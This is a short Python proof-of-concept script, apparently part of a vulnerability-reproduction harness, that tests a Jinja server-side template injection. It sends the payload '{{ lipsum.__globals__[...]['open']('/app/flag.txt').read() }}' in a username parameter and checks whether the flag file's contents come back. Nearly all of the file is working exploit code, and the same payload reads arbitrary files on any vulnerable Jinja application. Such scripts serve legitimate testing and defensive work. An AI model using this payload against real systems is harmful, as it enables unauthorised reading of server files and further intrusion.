"""SSTI variant: a different sink (``builtins.open``, no shell).

Instead of spawning ``cat`` through ``os.popen``, this reads the flag file
directly with the built-in ``open`` reached via ``__builtins__`` in the Jinja
global namespace. Distinct from the os.popen variants: no subprocess at all.
Same contract as ``poc_target.py``; never prints the flag.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")
payload = '{{ lipsum.__globals__["__builtins__"]["open"]("/app/flag.txt").read() }}'
url = f"{base}/?" + urllib.parse.urlencode({"username": payload})

try:
    try:
        body = urllib.request.urlopen(url, timeout=20).read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:  # a 4xx/5xx rejection still carries a body: no flag in it = blocked
        body = exc.read().decode("utf-8", "replace")
except Exception:  # the app did not answer (connection refused / reset / timeout)
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
